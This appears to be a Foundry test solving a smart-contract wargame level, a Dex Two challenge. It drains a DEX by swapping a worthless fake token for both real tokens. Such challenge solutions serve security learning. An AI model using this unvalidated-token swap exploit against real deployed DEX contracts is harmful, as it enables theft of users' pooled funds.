//SPDX-License-Identifier:MIT
pragma solidity ^0.8.0;

import "forge-std/Test.sol";
import "../../src/levels/Level23_Dex.sol";

contract Level23Test is Test {
    DexTwo public dex;
    SwappableTokenTwo public token_1;
    SwappableTokenTwo public token_2;
    FakeToken public fakeToken;
    address attacker = makeAddr("attacker");

    function setUp() public {
        dex = new DexTwo();
        token_1 = new SwappableTokenTwo(address(dex), "token_1", "T1", 110);
        token_2 = new SwappableTokenTwo(address(dex), "token_2", "T2", 110);
        fakeToken = new FakeToken();
        fakeToken.approve(address(dex), type(uint256).max);
        dex.setTokens(address(token_1), address(token_2));
        token_1.approve(address(this), address(dex), 100);
        token_2.approve(address(this), address(dex), 100);
        dex.add_liquidity(address(token_1), 100);
        dex.add_liquidity(address(token_2), 100);
        token_1.transfer(attacker, 10);
        token_2.transfer(attacker, 10);
        vm.startPrank(attacker);
        token_1.approve(attacker, address(dex), type(uint256).max);
        token_2.approve(attacker, address(dex), type(uint256).max);
        vm.stopPrank();
    }

    function test_Exploit() public {
        fakeToken.transfer(address(dex), 100);
        dex.swap(address(fakeToken), address(token_1), 100);
        fakeToken.transfer(address(dex), 200);
        dex.swap(address(fakeToken), address(token_2), 200);
        assertTrue(
            dex.balanceOf(address(token_1), address(dex)) == 0 || dex.balanceOf(address(token_2), address(dex)) == 0,
            "Not drained!"
        );
    }
}
